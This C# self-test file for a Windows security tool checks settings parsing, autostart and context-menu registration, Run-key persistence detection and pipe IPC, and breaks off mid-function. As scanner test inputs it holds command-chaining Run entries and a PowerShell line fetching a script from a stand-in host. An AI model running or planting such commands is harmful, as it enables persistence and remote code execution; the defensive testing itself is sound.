using System.Collections.Concurrent;
using System.Diagnostics;
using System.Globalization;
using System.IO;
using System.IO.Pipes;
using System.Security.AccessControl;
using System.Security.Cryptography;
using System.Security.Principal;
using System.Text;
using Microsoft.Win32;
using Microsoft.Win32.SafeHandles;
using SteamSentinel.App.Guard;
using SteamSentinel.App.Native;
using SteamSentinel.App.Services;
using SteamSentinel.Core.Inspection;
using SteamSentinel.Core.Models;
using SteamSentinel.Core.Reporting;
using SteamSentinel.Core.Rules;
using SteamSentinel.Core.Scanning;
using SteamSentinel.Core.Steam;
using SteamSentinel.Core.Utilities;

namespace SteamSentinel.SelfTest;

internal static partial class Program
{
    /// <summary>
    /// Phase 4 主动哨兵核心、IPC 与 Shell 集成测试套件。
    /// 全程采用隔离临时目录、独立测试注册表前缀（HKCU\Software\SteamSentinelTests\&lt;guid&gt;）与独立命名管道，零宿主机污染。
    /// </summary>
    private static async Task TestV050Phase4GuardAsync(string root, RuleSet baseRules)
    {
        string workDir = Path.Combine(root, "v050-p4-guard-" + Guid.NewGuid().ToString("N")[..8]);
        Directory.CreateDirectory(workDir);

        string testRegistryPrefix = $@"Software\SteamSentinelTests\P4Guard-{Guid.NewGuid():N}";
        string junctionDir = Path.Combine(workDir, "junction-target");
        string junctionLink = Path.Combine(workDir, "junction-link");
        Directory.CreateDirectory(junctionDir);
        Directory.CreateDirectory(junctionLink);
        V020RecoverySetJunction(junctionLink, junctionDir);

        try
        {
            TestGuardSettingsStore(workDir, junctionLink);
            TestShellIntegrationService(workDir, testRegistryPrefix, junctionLink);
            await TestSystemScannerRunExemptionAsync(workDir, baseRules, junctionLink);
            await TestSingleInstanceIpcAsync(workDir, junctionLink);
            await TestRestrictedWorkerPriorityAsync(workDir);
            await TestSteamChokepointWatcherAsync(workDir, testRegistryPrefix, baseRules);
            await TestWorkshopIncrementalWatcherAsync(workDir, junctionLink);
        }
        finally
        {
            try
            {
                using RegistryKey hkcu = RegistryKey.OpenBaseKey(RegistryHive.CurrentUser, RegistryView.Default);
                hkcu.DeleteSubKeyTree(testRegistryPrefix, throwOnMissingSubKey: false);
            }
            catch
            {
            }

            try
            {
                if (Directory.Exists(junctionLink))
                {
                    Directory.Delete(junctionLink, recursive: false);
                }
            }
            catch
            {
            }
        }
    }

    private static void TestGuardSettingsStore(string workDir, string junctionLink)
    {
        string settingsDir = Path.Combine(workDir, "guard-settings");
        Directory.CreateDirectory(settingsDir);
        string settingsPath = Path.Combine(settingsDir, "guard-settings.json");

        GuardSettings defaults = GuardSettingsStore.Load(settingsPath);
        Check("V050 GuardSettings 默认配置全部主动开关关闭且监听细项默认开启",
            defaults.SchemaVersion == 1 &&
            !defaults.GuardEnabled &&
            !defaults.AutoStartTray &&
            !defaults.MinimizeToTrayOnClose &&
            !defaults.ContextMenuEnabled &&
            defaults.WatchSteamChokepoints &&
            defaults.WatchWorkshopDownloads &&
            defaults.PausedUntilUtc is null);

        DateTimeOffset now = new(2026, 12, 17, 12, 0, 0, TimeSpan.Zero);
        DateTimeOffset pauseUntil = now.AddMinutes(30);
        GuardSettings saved = new()
        {
            GuardEnabled = true,
            AutoStartTray = true,
            MinimizeToTrayOnClose = true,
            ContextMenuEnabled = true,
            WatchSteamChokepoints = false,
            WatchWorkshopDownloads = true,
            PausedUntilUtc = pauseUntil
        };
        GuardSettingsStore.Save(saved, settingsPath);
        GuardSettings reloaded = GuardSettingsStore.Load(settingsPath);
        string[] leftoverTmp = Directory.GetFiles(settingsDir, "*.tmp");

        Check("V050 GuardSettings 原子读写回环一致、暂停时间判断准确且无残留临时文件",
            reloaded.GuardEnabled &&
            reloaded.AutoStartTray &&
            reloaded.MinimizeToTrayOnClose &&
            reloaded.ContextMenuEnabled &&
            !reloaded.WatchSteamChokepoints &&
            reloaded.WatchWorkshopDownloads &&
            reloaded.PausedUntilUtc == pauseUntil &&
            reloaded.IsPausedAt(now) &&
            !reloaded.IsPausedAt(pauseUntil) &&
            leftoverTmp.Length == 0);

        string oversizePath = Path.Combine(settingsDir, "oversize.json");
        File.WriteAllText(oversizePath, new string(' ', GuardSettingsStore.MaximumFileBytes + 16), Encoding.UTF8);
        bool oversizeRejected = ThrowsGuardException<InvalidDataException>(() => GuardSettingsStore.Load(oversizePath));

        string dupPath = Path.Combine(settingsDir, "dup.json");
        File.WriteAllText(dupPath, "{\"SchemaVersion\":1,\"GuardEnabled\":false,\"GuardEnabled\":true}", Encoding.UTF8);
        bool dupRejected = ThrowsGuardException<InvalidDataException>(() => GuardSettingsStore.Load(dupPath));

        string unknownFieldPath = Path.Combine(settingsDir, "unknown.json");
        File.WriteAllText(unknownFieldPath, "{\"SchemaVersion\":1,\"GuardEnabled\":true,\"EvilExtra\":1}", Encoding.UTF8);
        GuardSettingsRead fallbackRead = GuardSettingsStore.Read(unknownFieldPath);

        Check("V050 GuardSettings 拒绝超 64 KiB、重复键与未映射字段并在损坏时安全回退",
            oversizeRejected &&
            dupRejected &&
            fallbackRead.Error == GuardSettingsError.Invalid &&
            !fallbackRead.Settings.GuardEnabled);

        string junctionSettings = Path.Combine(junctionLink, "guard-settings.json");
        bool uncRejected = ThrowsGuardException<IOException>(() => GuardSettingsStore.Save(saved, @"\\evil-server\share\guard-settings.json"));
        bool junctionRejected = ThrowsGuardException<IOException>(() => GuardSettingsStore.Save(saved, junctionSettings));
        Check("V050 GuardSettings 拒绝 UNC 与重解析点路径", uncRejected && junctionRejected);
    }

    private static void TestShellIntegrationService(string workDir, string testRegistryPrefix, string junctionLink)
    {
        string appDir = Path.Combine(workDir, "fake-app");
        Directory.CreateDirectory(appDir);
        string launcherPath = Path.Combine(appDir, "SteamSentinel.exe");
        File.WriteAllBytes(launcherPath, "MZ_FAKE_LAUNCHER"u8.ToArray());

        string shellPrefix = $@"{testRegistryPrefix}\Shell";
        ShellIntegrationService service = new(shellPrefix, () => launcherPath);
        try
        {
            ShellIntegrationState initial = service.ReadState();
            Check("V050 ShellIntegrationService 初始隔离注册表状态全部未启用",
                !initial.AutoStartEnabled && !initial.ContextMenuEnabled && initial.AutoStartCommand is null);

            service.ApplyAutoStart(true);
            ShellIntegrationState afterAutoOn = service.ReadState();
            string expectedRunCmd = $"\"{Path.GetFullPath(launcherPath)}\" --tray";
            service.ApplyAutoStart(false);
            ShellIntegrationState afterAutoOff = service.ReadState();

            Check("V050 ShellIntegrationService 启停开机自启精确写入并清理 HKCU Run 命令行",
                afterAutoOn.AutoStartEnabled &&
                afterAutoOn.AutoStartCommand == expectedRunCmd &&
                !afterAutoOff.AutoStartEnabled &&
                afterAutoOff.AutoStartCommand is null);

            using (DisplayText.UseCulture(DisplayText.Chinese))
            {
                service.ApplyContextMenu(true);
            }

            ShellIntegrationState cmZh = service.ReadState();
            string fileCmd = ReadHkcuDefaultValue(service.FileContextMenuKeyPath + @"\command") ?? string.Empty;
            string dirIcon = ReadHkcuNamedValue(service.DirectoryContextMenuKeyPath, "Icon") ?? string.Empty;
            string expectedInspectCmd = $"\"{Path.GetFullPath(launcherPath)}\" --inspect \"%1\"";
            string expectedIcon = $"\"{Path.GetFullPath(launcherPath)}\",0";

            Check("V050 ShellIntegrationService 启用右键菜单同时配置 * 与 Directory 的标签/图标/命令",
                cmZh.FileContextMenuEnabled &&
                cmZh.DirectoryContextMenuEnabled &&
                cmZh.ContextMenuEnabled &&
                cmZh.FileContextMenuLabel == "用 SteamSentinel 沙箱预检" &&
                cmZh.DirectoryContextMenuLabel == "用 SteamSentinel 沙箱预检" &&
                fileCmd == expectedInspectCmd &&
                dirIcon == expectedIcon);

            bool refreshedEn = service.RefreshContextMenuLabels(DisplayText.English);
            ShellIntegrationState cmEn = service.ReadState();
            bool refreshedZh = service.RefreshContextMenuLabels(DisplayText.Chinese);
            ShellIntegrationState cmZhAgain = service.ReadState();

            Check("V050 ShellIntegrationService 支持中英文双语右键菜单标签热刷新且保持命令不变",
                refreshedEn &&
                refreshedZh &&
                cmEn.FileContextMenuLabel == "Inspect in SteamSentinel Sandbox" &&
                cmEn.DirectoryContextMenuLabel == "Inspect in SteamSentinel Sandbox" &&
                cmZhAgain.FileContextMenuLabel == "用 SteamSentinel 沙箱预检" &&
                ReadHkcuDefaultValue(service.FileContextMenuKeyPath + @"\command") == expectedInspectCmd);

            string wrongExe = Path.Combine(appDir, "NotSteamSentinel.exe");
            File.WriteAllBytes(wrongExe, "MZ"u8.ToArray());
            string junctionExe = Path.Combine(junctionLink, "SteamSentinel.exe");
            File.WriteAllBytes(Path.Combine(Path.GetDirectoryName(junctionLink)!, "junction-target", "SteamSentinel.exe"), "MZ"u8.ToArray());

            bool wrongNameRejected = ThrowsGuardException<InvalidDataException>(() => service.ApplyAutoStart(true, wrongExe));
            bool relativeRejected = ThrowsGuardException<InvalidDataException>(() => service.ApplyAutoStart(true, @"relative\SteamSentinel.exe"));
            bool missingRejected = ThrowsGuardException<InvalidDataException>(() => service.ApplyContextMenu(true, Path.Combine(appDir, "missing", "SteamSentinel.exe")));
            bool uncRejected = ThrowsGuardException<InvalidDataException>(() => service.ApplyContextMenu(true, @"\\server\share\SteamSentinel.exe"));
            bool reparseRejected = ThrowsGuardException<InvalidDataException>(() => service.ApplyAutoStart(true, junctionExe));

            service.RemoveAll();
            ShellIntegrationState afterCleanup = service.ReadState();
            bool refreshWhenDisabled = service.RefreshContextMenuLabels(DisplayText.English);

            Check("V050 ShellIntegrationService 拒绝非 SteamSentinel.exe/相对/缺失/UNC/重解析点路径并彻底卸载清理",
                wrongNameRejected &&
                relativeRejected &&
                missingRejected &&
                uncRejected &&
                reparseRejected &&
                !afterCleanup.AutoStartEnabled &&
                !afterCleanup.FileContextMenuEnabled &&
                !afterCleanup.DirectoryContextMenuEnabled &&
                !refreshWhenDisabled);
        }
        finally
        {
            service.CleanupTestRoot();
        }
    }

    private static async Task TestSystemScannerRunExemptionAsync(string workDir, RuleSet baseRules, string junctionLink)
    {
        string appExePath = Path.Combine(AppContext.BaseDirectory, "SteamSentinel.exe");
        bool hasBuiltLauncher = File.Exists(appExePath);

        string portableDir = Path.Combine(workDir, "portable-product");
        Directory.CreateDirectory(portableDir);
        string portableExe = Path.Combine(portableDir, "SteamSentinel.exe");
        if (hasBuiltLauncher)
        {
            File.Copy(appExePath, portableExe, overwrite: true);
        }
        else
        {
            File.WriteAllBytes(portableExe, "MZ_PORTABLE_PRODUCT"u8.ToArray());
        }

        // 同时准备一份未带清单与产品身份的临时目录同名文件，验证仅凭文件名不得盲目放行
        string untrustedDir = Path.Combine(workDir, "untrusted-temp");
        Directory.CreateDirectory(untrustedDir);
        string untrustedExe = Path.Combine(untrustedDir, "SteamSentinel.exe");
        File.WriteAllBytes(untrustedExe, "MZ_UNTRUSTED_TEMP_EXE"u8.ToArray());

        string legitCommand = $"\"{portableExe}\" --tray";
        string effectiveLauncher = hasBuiltLauncher ? appExePath : portableExe;
        string legitCommandFromAppDir = $"\"{effectiveLauncher}\" --tray";

        RuleSet testRules = new()
        {
            KnownHashes = [.. baseRules.KnownHashes],
            KnownDomains = [.. baseRules.KnownDomains, "guard-run-evil.invalid"],
            KnownProcessNames = [.. baseRules.KnownProcessNames],
            KnownRunValueNames = [.. baseRules.KnownRunValueNames],
            KnownTaskNames = [.. baseRules.KnownTaskNames],
            KnownPathTemplates = [.. baseRules.KnownPathTemplates],
            SuspiciousStrings = [.. baseRules.SuspiciousStrings],
            SteamInjectionNames = [.. baseRules.SteamInjectionNames],
            DangerousExtensions = [.. baseRules.DangerousExtensions],
            ArchiveExtensions = [.. baseRules.ArchiveExtensions]
        };

        // 附加一条精确匹配合法路径的规则，专门验证合法 SteamSentinelTray 会先于规则匹配被安全豁免
        RuleSet strictExemptionRules = new()
        {
            KnownHashes = [.. testRules.KnownHashes],
            KnownDomains = [.. testRules.KnownDomains],
            KnownProcessNames = [.. testRules.KnownProcessNames, "SteamSentinel.exe"],
            KnownRunValueNames = [.. testRules.KnownRunValueNames],
            KnownTaskNames = [.. testRules.KnownTaskNames],
            KnownPathTemplates = [.. testRules.KnownPathTemplates],
            SuspiciousStrings = [.. testRules.SuspiciousStrings],
            SteamInjectionNames = [.. testRules.SteamInjectionNames],
            DangerousExtensions = [.. testRules.DangerousExtensions],
            ArchiveExtensions = [.. testRules.ArchiveExtensions]
        };

        SystemScanner scanner = new(strictExemptionRules);
        const string runKeyPath = @"Software\Microsoft\Windows\CurrentVersion\Run";
        const string runOnceKeyPath = @"Software\Microsoft\Windows\CurrentVersion\RunOnce";

        bool legitSkipped = SystemScanner.IsLegitimateTrayAutoStartEntry(
                                "HKCU",
                                runKeyPath,
                                "SteamSentinelTray",
                                legitCommand,
                                trustedProductDirectoryOverride: portableDir) &&
                            scanner.InspectRunEntry(
                                "HKCU",
                                RegistryView.Default,
                                runKeyPath,
                                "SteamSentinelTray",
                                legitCommand,
                                trustedProductDirectoryOverride: portableDir) is null &&
                            (!hasBuiltLauncher ||
                             (SystemScanner.IsLegitimateTrayAutoStartEntry("HKCU", runKeyPath, "SteamSentinelTray", legitCommandFromAppDir) &&
                              scanner.InspectRunEntry("HKCU", RegistryView.Default, runKeyPath, "SteamSentinelTray", legitCommandFromAppDir) is null));

        Check("V050 SystemScanner.ScanRunKeys 安全豁免合法 HKCU Run SteamSentinelTray 启动项", legitSkipped);

        string[] disguisedCommands =
        [
            $"\"{effectiveLauncher}\" --tray && cmd /c calc.exe",
            $"\"{effectiveLauncher}\" --tray | evil.exe",
            $"\"{effectiveLauncher}\" --tray > C:\\temp\\out.txt",
            $"\"{effectiveLauncher}\" --tray --extra-arg",
            $"{effectiveLauncher} --tray",
            $"\"{effectiveLauncher}\" --inspect \"C:\\foo\"",
            $"\"{Path.Combine(untrustedDir, "WindowsUpdatem.exe")}\" --tray",
            $"\"{Path.Combine(junctionLink, "SteamSentinel.exe")}\" --tray"
        ];

        bool allDisguisesRejected = disguisedCommands.All(cmd =>
            !SystemScanner.IsLegitimateTrayAutoStartEntry("HKCU", runKeyPath, "SteamSentinelTray", cmd, trustedProductDirectoryOverride: portableDir));

        bool wrongHiveOrKeyRejected =
            !SystemScanner.IsLegitimateTrayAutoStartEntry("HKLM", runKeyPath, "SteamSentinelTray", legitCommand, trustedProductDirectoryOverride: portableDir) &&
            !SystemScanner.IsLegitimateTrayAutoStartEntry("HKCU", runOnceKeyPath, "SteamSentinelTray", legitCommand, trustedProductDirectoryOverride: portableDir);

        Finding? chainedMaliciousFinding = scanner.InspectRunEntry(
            "HKCU",
            RegistryView.Default,
            runKeyPath,
            "SteamSentinelTray",
            $"\"{effectiveLauncher}\" --tray && powershell -c Invoke-WebRequest https://guard-run-evil.invalid/a.ps1",
            trustedProductDirectoryOverride: portableDir);

        Finding? spoofedMalwareExeFinding = scanner.InspectRunEntry(
            "HKCU",
            RegistryView.Default,
            runKeyPath,
            "SteamSentinelTray",
            $"\"{Path.Combine(untrustedDir, "WindowsUpdatem.exe")}\" --tray",
            trustedProductDirectoryOverride: portableDir);

        Check("V050 SystemScanner.ScanRunKeys 严拒同名伪装命令链接/管道/重定向/额外参数并准确检出恶意 Run 项",
            allDisguisesRejected &&
            wrongHiveOrKeyRejected &&
            chainedMaliciousFinding is { RuleId: "PERSISTENCE-RUN-KNOWN", Severity: FindingSeverity.High } &&
            spoofedMalwareExeFinding is { RuleId: "PERSISTENCE-RUN-KNOWN", Severity: FindingSeverity.High });

        bool untrustedDirRejected = !SystemScanner.IsLegitimateTrayAutoStartEntry(
            "HKCU",
            runKeyPath,
            "SteamSentinelTray",
            $"\"{untrustedExe}\" --tray");

        // 构造完整的便携版 SHA256SUMS.txt 清单夹具，验证 InstallationSecurity.Evaluate 认可有效产品目录
        await WriteMinimalPortableManifestAsync(portableDir);
        bool portableManifestAccepted = SystemScanner.IsLegitimateTrayAutoStartEntry(
            "HKCU",
            runKeyPath,
            "SteamSentinelTray",
            legitCommand);

        Check("V050 SystemScanner 拒绝非受信任临时目录未校验副本，放行带完整 SHA256SUMS 清单的本地产品包",
            untrustedDirRejected && portableManifestAccepted);

        // 验证签名分支：即使 ProductName="SteamSentinel" 且签名为 Valid，非受信任指纹也严禁豁免
        string signedUntrustedDir = Path.Combine(workDir, "signed-untrusted");
        Directory.CreateDirectory(signedUntrustedDir);
        string signedProductExe = Path.Combine(signedUntrustedDir, "SteamSentinel.exe");
        if (hasBuiltLauncher)
        {
            File.Copy(appExePath, signedProductExe, overwrite: true);
        }
        else
        {
            File.Copy(ResolveSignedDotnetHostPath(), signedProductExe, overwrite: true);
        }

        string? readProductName;
        using (FileStream fs = RelatedArtifactReader.Open(signedProductExe))
        {
            readProductName = SystemScanner.TryReadPeProductName(fs);
        }

        string signedCmd = $"\"{signedProductExe}\" --tray";
        bool untrustedValidRejected = !SystemScanner.IsLegitimateTrayAutoStartEntry(
            "HKCU",
            runKeyPath,
            "SteamSentinelTray",
            signedCmd,
            trustedProductDirectoryOverride: null,
            signatureVerifier: (_, _) => new SignatureResult(SignatureStatus.Valid, "Third-party valid cert")
            {
                SignerThumbprint = new string('B', 40),
                SignerSubject = "CN=ThirdParty Vendor"
            });

        bool missingThumbprintValidRejected = !SystemScanner.IsLegitimateTrayAutoStartEntry(
            "HKCU",
            runKeyPath,
            "SteamSentinelTray",
            signedCmd,
            trustedProductDirectoryOverride: null,
            signatureVerifier: (_, _) => new SignatureResult(SignatureStatus.Valid, "Valid without thumbprint"));

        bool trustedThumbprintMatched = SystemScanner.IsLegitimateTrayAutoStartEntry(
            "HKCU",
            runKeyPath,
            "SteamSentinelTray",
            signedCmd,
            trustedProductDirectoryOverride: null,
            signatureVerifier: (_, _) => new SignatureResult(SignatureStatus.Valid, "Trusted SteamSentinel publisher")
            {
                SignerThumbprint = RulePackageManager.SigningKeyId,
                SignerSubject = "CN=SteamSentinel"
            });

        string wrongProductDir = Path.Combine(workDir, "wrong-product-signed");
        Directory.CreateDirectory(wrongProductDir);
        string wrongProductExe = Path.Combine(wrongProductDir, "SteamSentinel.exe");
        File.Copy(ResolveSignedDotnetHostPath(), wrongProductExe, overwrite: true);
        bool wrongProductRejected = !SystemScanner.IsLegitimateTrayAutoStartEntry(
            "HKCU",
            runKeyPath,
            "SteamSentinelTray",
            $"\"{wrongProductExe}\" --tray",
            trustedProductDirectoryOverride: null,
            signatureVerifier: (_, _) => new SignatureResult(SignatureStatus.Valid, "Trusted thumbprint but wrong ProductName")
            {
                SignerThumbprint = RulePackageManager.SigningKeyId
            });

        Check("V050 SystemScanner 严拒非受信任指纹的 Valid 模拟签名并校验句柄绑定的 ProductName",
            untrustedValidRejected &&
            missingThumbprintValidRejected &&
            wrongProductRejected &&
            (!hasBuiltLauncher ||
             (!string.IsNullOrWhiteSpace(readProductName) &&
              readProductName.StartsWith("SteamSentinel", StringComparison.OrdinalIgnoreCase) &&
              trustedThumbprintMatched)));
    }

    private static async Task TestSingleInstanceIpcAsync(string workDir, string junctionLink)
    {
        string mutexName = $"Local\\SteamSentinel.P4Test.{Guid.NewGuid():N}";
        string pipeName = $"SteamSentinel.P4Pipe.{Guid.NewGuid():N}";

        string inspectTarget = Path.Combine(workDir, "inspect-sample.dll");
        await File.WriteAllBytesAsync(inspectTarget, "MZ_INSPECT_IPC"u8.ToArray());

        ConcurrentQueue<SingleInstanceCommand> received = new();

        await using (SingleInstanceIpc primary = new(mutexName, pipeName))
        {
            bool acquiredFirst = primary.TryAcquirePrimary();
            using SingleInstanceIpc secondary = new(mutexName, pipeName);
            bool acquiredSecond = secondary.TryAcquirePrimary();

            PipeSecurity pipeSecurity = SingleInstanceIpc.BuildCurrentUserOnlyPipeSecurity();
            using WindowsIdentity currentUser = WindowsIdentity.GetCurrent();
            AuthorizationRuleCollection rules = pipeSecurity.GetAccessRules(includeExplicit: true, includeInherited: false, typeof(SecurityIdentifier));
            bool onlyCurrentUserFullControl =
                rules.Count == 1 &&
                rules[0] is PipeAccessRule pipeRule &&
                pipeRule.AccessControlType == AccessControlType.Allow &&
                pipeRule.PipeAccessRights == PipeAccessRights.FullControl &&
                pipeRule.IdentityReference.Equals(currentUser.User);

            Check("V050 SingleInstanceIpc 互斥体防重入且 PipeSecurity 仅授予当前登录用户 SID FullControl",
                acquiredFirst && primary.IsPrimaryOwner && !acquiredSecond && !secondary.IsPrimaryOwner && onlyCurrentUserFullControl);

            TaskCompletionSource<bool> twoCommandsReceived = new(TaskCreationOptions.RunContinuationsAsynchronously);
            primary.StartServer(cmd =>
            {
                received.Enqueue(cmd);
                if (received.Count >= 2)
                {
                    twoCommandsReceived.TrySetResult(true);
                }
            });

            bool showForwarded = await secondary.TryForwardToRunningInstanceAsync(
                new SingleInstanceCommand(SingleInstanceCommandKind.Show),
                TimeSpan.FromSeconds(2));
            bool inspectForwarded = await secondary.TryForwardToRunningInstanceAsync(
                new SingleInstanceCommand(SingleInstanceCommandKind.Inspect, inspectTarget),
                TimeSpan.FromSeconds(2));

            bool allReceived = false;
            if (showForwarded && inspectForwarded)
            {
                try
                {
                    await twoCommandsReceived.Task.WaitAsync(TimeSpan.FromSeconds(3));
                    allReceived = true;
                }
                catch (TimeoutException)
                {
                    allReceived = false;
                }
            }

            SingleInstanceCommand[] list = received.ToArray();

            Check("V050 SingleInstanceIpc Show 与 Inspect 命令在 2 秒内成功转发并标准化本地路径",
                showForwarded &&
                inspectForwarded &&
                allReceived &&
                list.Length == 2 &&
                list[0] == new SingleInstanceCommand(SingleInstanceCommandKind.Show, null) &&
                list[1] == new SingleInstanceCommand(SingleInstanceCommandKind.Inspect, Path.GetFullPath(inspectTarget)));

            // 原始管道发送超 8 KiB 与多行注入载荷，服务端必须静默拒绝且不触发回调
            int baselineCount = received.Count;
            string hugePath = "C:\\" + new string('a', SingleInstanceIpc.MaximumMessageBytes + 128) + ".dll";
            string hugeJson = $"{{\"command\":\"Inspect\",\"targetPath\":\"{hugePath.Replace("\\", "\\\\")}\"}}\n";
            await SendRawPipePayloadAsync(pipeName, Encoding.UTF8.GetBytes(hugeJson));
            await SendRawPipePayloadAsync(pipeName, Encoding.UTF8.GetBytes("{\"command\":\"Show\"}\n{\"command\":\"Show\"}\n"));

            // 原始管道发送 UNC 路径、相对路径及重解析点路径，服务端必须校验拦截
            await SendRawPipePayloadAsync(pipeName, Encoding.UTF8.GetBytes("{\"command\":\"Inspect\",\"targetPath\":\"\\\\\\\\evil-host\\\\share\\\\drop.dll\"}\n"));
            await SendRawPipePayloadAsync(pipeName, Encoding.UTF8.GetBytes("{\"command\":\"Inspect\",\"targetPath\":\"relative\\\\drop.dll\"}\n"));
            string junctionTargetJson = Path.Combine(junctionLink, "evil.dll").Replace("\\", "\\\\");
            await SendRawPipePayloadAsync(pipeName, Encoding.UTF8.GetBytes($"{{\"command\":\"Inspect\",\"targetPath\":\"{junctionTargetJson}\"}}\n"));
            await Task.Delay(150);

            Check("V050 SingleInstanceIpc 服务端拦截超 8 KiB、多行载荷及 UNC/相对/重解析点路径",
                received.Count == baselineCount);

            bool clientRejectsOversize = ThrowsGuardException<InvalidDataException>(() =>
                SingleInstanceIpc.SerializeWireCommand(new SingleInstanceCommand(SingleInstanceCommandKind.Inspect, hugePath)));
            bool clientRejectsUnc = ThrowsGuardException<InvalidDataException>(() =>
                SingleInstanceIpc.SerializeWireCommand(new SingleInstanceCommand(SingleInstanceCommandKind.Inspect, @"\\evil-host\share\a.dll")));

            Check("V050 SingleInstanceIpc 序列化端同样拒绝超限与不安全路径命令",
                clientRejectsOversize && clientRejectsUnc);

            const string expectedSid = "S-1-5-21-1000-2000-3000-1001";
            bool identityMatrixOk =
                SingleInstanceIpc.IsPeerIdentityAllowed(1234, 1, expectedSid, 1, expectedSid) &&
                SingleInstanceIpc.IsPeerIdentityAllowed(1234, 1, expectedSid, 1, expectedSid.ToLowerInvariant()) &&
                !SingleInstanceIpc.IsPeerIdentityAllowed(0, 1, expectedSid, 1, expectedSid) &&
                !SingleInstanceIpc.IsPeerIdentityAllowed(1234, 1, expectedSid, 2, expectedSid) &&
                !SingleInstanceIpc.IsPeerIdentityAllowed(1234, 1, expectedSid, null, expectedSid) &&
                !SingleInstanceIpc.IsPeerIdentityAllowed(1234, 1, expectedSid, 1, "S-1-5-21-1000-2000-3000-1002") &&
                !SingleInstanceIpc.IsPeerIdentityAllowed(1234, 1, expectedSid, 1, null) &&
                !SingleInstanceIpc.IsPeerIdentityAllowed(1234, 1, expectedSid, 1, "   ") &&
                !SingleInstanceIpc.IsPeerIdentityAllowed(1234, 1, "   ", 1, expectedSid);

            Check("V050 SingleInstanceIpc IsPeerIdentityAllowed 严格核验 PID、Session 与 TokenUser SID 边界矩阵",
                identityMatrixOk);

            int beforeRejectedServerCount = received.Count;
            bool verifyServerCalled = false;
            bool rejectedServerForward = await SingleInstanceIpc.TryForwardToRunningInstanceAsync(
                new SingleInstanceCommand(SingleInstanceCommandKind.Show),
                pipeName,
                TimeSpan.FromSeconds(2),
                handle =>
                {
                    verifyServerCalled = handle is { IsInvalid: false, IsClosed: false };
                    return false;
                });
            await Task.Delay(100);

            Check("V050 SingleInstanceIpc 客户端对端校验失败时立即中止转发且服务端零接收",
                verifyServerCalled && !rejectedServerForward && received.Count == beforeRejectedServerCount);
        }

        // 释放后：新实例可重新抢占互斥体，且无服务端监听时转发安全超时返回 false
        using SingleInstanceIpc reacquired = new(mutexName, pipeName);
        bool canReacquire = reacquired.TryAcquirePrimary();
        bool forwardWhenNoServer = await SingleInstanceIpc.TryForwardToRunningInstanceAsync(
            new SingleInstanceCommand(SingleInstanceCommandKind.Show),
            pipeName,
            TimeSpan.FromMilliseconds(250));

        Check("V050 SingleInstanceIpc DisposeAsync 释放互斥体与管道后支持重新抢占且无服务时返回 false",
            canReacquire && !forwardWhenNoServer);

        string rejectClientMutex = $"Local\\SteamSentinel.P4RejectTest.{Guid.NewGuid():N}";
        string rejectClientPipe = $"SteamSentinel.P4RejectPipe.{Guid.NewGuid():N}";
        int rejectedClientCallbackCount = 0;
        TaskCompletionSource<bool> verifierSawValidHandle = new(TaskCreationOptions.RunContinuationsAsynchronously);
        await using (SingleInstanceIpc rejectingServer = new(
            rejectClientMutex,
            rejectClientPipe,
            handle =>
            {
                verifierSawValidHandle.TrySetResult(handle is { IsInvalid: false, IsClosed: false });
                return false;
            }))
        {
            rejectingServer.StartServer(_ => Interlocked.Increment(ref rejectedClientCallbackCount));
            bool forwardedToRejectingServer = await SingleInstanceIpc.TryForwardToRunningInstanceAsync(
                new SingleInstanceCommand(SingleInstanceCommandKind.Show),
                rejectClientPipe,
                TimeSpan.FromSeconds(2));
            bool verifierInvoked = false;
            try
            {
                verifierInvoked = await verifierSawValidHandle.Task.WaitAsync(TimeSpan.FromSeconds(1));
            }
            catch (TimeoutException)
            {
                verifierInvoked = false;
            }

            await Task.Delay(100);

            Check("V050 SingleInstanceIpc 服务端对端校验失败时静默断开且不触发回调也不返回 0x06",
                verifierInvoked && !forwardedToRejectingServer && Volatile.Read(ref rejectedClientCallbackCount) == 0);
        }
    }

    private static async Task TestRestrictedWorkerPriorityAsync(string workDir)
    {
        bool flagMappingOk =
            RestrictedProcess.ResolveCreationPriorityFlag(null) == 0 &&
            RestrictedProcess.ResolveCreationPriorityFlag(ProcessPriorityClass.Normal) == 0x00000020u &&
            RestrictedProcess.ResolveCreationPriorityFlag(ProcessPriorityClass.Idle) == 0x00000040u &&
            RestrictedProcess.ResolveCreationPriorityFlag(ProcessPriorityClass.BelowNormal) == 0x00004000u &&
            ThrowsGuardException<ArgumentOutOfRangeException>(() =>
                RestrictedProcess.ResolveCreationPriorityFlag(ProcessPriorityClass.RealTime));

        Check("V050 RestrictedProcess 优先级标志位映射准确且默认 null 保持零变更", flagMappingOk);

        string workerPath = ResolveArchiveWorkerExecutablePath();
        string sampleFile = Path.Combine(workDir, "worker-priority-sample.txt");
        await File.WriteAllTextAsync(sampleFile, "harmless workshop inspection sample", Encoding.UTF8);

        using JobObject job = new(512L * 1024 * 1024);
        string sandboxDir = Path.Combine(workDir, "restricted-priority-cwd");
        Directory.CreateDirectory(sandboxDir);
        using (RestrictedProcess proc = RestrictedProcess.Start(workerPath, sandboxDir, job, ProcessPriorityClass.BelowNormal))
        {
            ProcessPriorityClass actualPriority = proc.GetProcessPriorityClass();
            Check("V050 RestrictedProcess.Start 支持以 BelowNormal 优先级拉起受限 Worker",
                actualPriority == ProcessPriorityClass.BelowNormal);
        }

        ArchiveWorkerClient client = new(workerPath, ProcessPriorityClass.BelowNormal);
        ScanOptions options = new()
        {
            Mode = ScanMode.Quick,
            IncludeSystem = false,
            IncludeSteam = false,
            IncludeWorkshop = false,
            InspectArchives = false,
            UseAmsi = false,
            PerformanceMode = ScanPerformanceMode.LowImpact,
            MaximumParallelFiles = 1,
            CustomRoots = [sampleFile]
        };

        using CancellationTokenSource cts = new(TimeSpan.FromSeconds(30));
        ScanReport report = await client.RunAsync(
            options,
            static (req, _) => Task.FromResult(new ArchivePasswordResponse(req.RequestId, true, null, false)),
            progress: null,
            cts.Token);

        Check("V050 ArchiveWorkerClient 以 BelowNormal 默认优先级完成隔离扫描",
            report.CompletedAtUtc is not null && report.Findings.Count == 0);
    }

    private static async Task TestSteamChokepointWatcherAsync(string workDir, string testRegistryPrefix, RuleSet baseRules)
    {
        string steamRoot = Path.Combine(workDir, "steam-chokepoint");
        string pkgDir = Path.Combine(steamRoot, "package");
        string binDir = Path.Combine(steamRoot, "bin");
        string win64Dir = Path.Combine(steamRoot, "win64");
        string steamUiDir = Path.Combine(steamRoot, "steamui");
        Directory.CreateDirectory(pkgDir);
        Directory.CreateDirectory(binDir);
        Directory.CreateDirectory(win64Dir);
        Directory.CreateDirectory(steamUiDir);

        byte[] officialSteamExe = "MZ_OFFICIAL_STEAM_EXE_P4"u8.ToArray();
